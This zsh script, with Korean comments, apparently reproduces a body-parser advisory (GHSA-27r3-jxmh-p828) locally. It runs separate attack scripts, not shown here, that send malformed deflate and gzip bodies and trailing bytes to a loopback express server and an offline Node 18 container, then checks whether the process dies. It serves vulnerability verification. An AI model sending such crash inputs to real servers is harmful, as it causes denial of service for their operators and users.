#!/bin/zsh
# GHSA-27r3-jxmh-p828(body-parser 압축 본문 뒤 바이트로 프로세스 종료) 로컬 재현 시도. 클라우드에 보내지 않음.
# 사용: run-repro.sh <a35a5b6의 app/package.json · package-lock.json으로 npm ci 한 폴더>
# srv.js = app/server.js:82와 같은 express.json() 기본값만 둔 최소 서버(127.0.0.1:18087)
set -u; H=${0:A:h}; PKG=$1
alive() { kill -0 $1 2>/dev/null && echo "살아 있음" || echo "프로세스 종료됨"; }
start() { node $H/srv.js $PKG >/dev/null 2>&1 & SP=$!; sleep 0.8; }
echo "# Node $(node -v) · body-parser $(node -p "require('$PKG/node_modules/body-parser/package.json').version")"
n=0
start; n=$((n+1)); echo "$n) $(python3 -I $H/attack.py) → $(alive $SP)"; kill $SP 2>/dev/null; wait $SP 2>/dev/null
for m in deflate gzip deflate-zero gzip-zero; do start; n=$((n+1)); echo "$n) $(python3 -I $H/attack2.py $m) → $(alive $SP)"; kill $SP 2>/dev/null; wait $SP 2>/dev/null; done
for c in "deflate 41414141" "deflate 789c4141" "gzip 1f8b4141" "gzip 1f8b0800" "deflate ffffffff"; do start; n=$((n+1)); echo "$n) $(python3 -I $H/attack3.py ${=c}) → $(alive $SP)"; kill $SP 2>/dev/null; wait $SP 2>/dev/null; done
echo "# Node 18 컨테이너(docker node:18-slim, 네트워크 없음)"
for c in "gzip TRAIL1" "deflate TRAIL1" "gzip LATE" "deflate LATE"; do docker rm -f bp18 >/dev/null 2>&1
  docker run -d --name bp18 --network none -v $H:/h:ro -v $PKG:/pkg:ro node:18-slim node /h/srv.js /pkg >/dev/null; sleep 1.2; n=$((n+1))
  r=$(docker exec bp18 node /h/atk.js ${=c} 2>&1); sleep 1
  echo "$n) $r ($(docker exec bp18 node -v 2>/dev/null || echo -)) → $([[ $(docker inspect -f '{{.State.Running}}' bp18) == true ]] && echo 살아 있음 || echo 프로세스 종료됨)"; done
docker rm -f bp18 >/dev/null 2>&1; echo "총 ${n}회"
